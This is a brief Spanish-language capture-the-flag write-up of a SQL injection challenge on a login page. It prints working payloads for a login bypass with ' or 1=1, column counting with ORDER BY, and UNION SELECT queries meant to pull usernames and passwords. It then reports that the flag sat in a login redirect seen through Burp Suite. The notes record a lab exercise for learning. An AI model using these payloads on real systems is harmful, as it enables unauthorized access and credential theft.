Nos presentan un login. Probamos cualquier cosa y vemos que al poner credenciales invalidas nos muestran como es la query. Vemos que es la tipica
```
SQL query: SELECT id FROM users WHERE password = '' AND username = ''
```
por ende si ponemos en el campo password
```
asd' or 1=1; --
```

podremos bypassear el login. 
Una vez dentro veremos una tabla con ciudades y telefonos. 

Me puse a probar varias querys
```
' or 1=1; --> para ver todas las ciudades
```
Luego me puse a probar cosas para ver cuantas columnas tiene la tabla de esta forma
```
Algiers' ORDER BY x --
```

Algiers es una ciudad que vimos que aparece listada, fui variando el numero x hasta que de repente dejo de mostrar resultado, con esto encontre que x=3.

Al saber esto intente probar cosas del estilo
```
Algiers' UNION SELECT 1,1,1; -- 
```

![[Pasted image 20251204205312.png]]
Y con esto intente printear los valores de la tabla users de forma
```
Algiers' UNION SELECT username,password,1 FROM users; -- 
```
pero no encontre nada, segui probando cosas y nada. 

Vi un writeup y resulta que nos olvidamos de revisar con burpsuite la request del login.  Asi que si volvemos y revisamos la request al loggearnos veremos una redireccion con la flag en el codigo fuente.
![[Pasted image 20251204210806.png]]

Intente revisarla con la herramienta del desarrollador pero no habia visto la redireccion.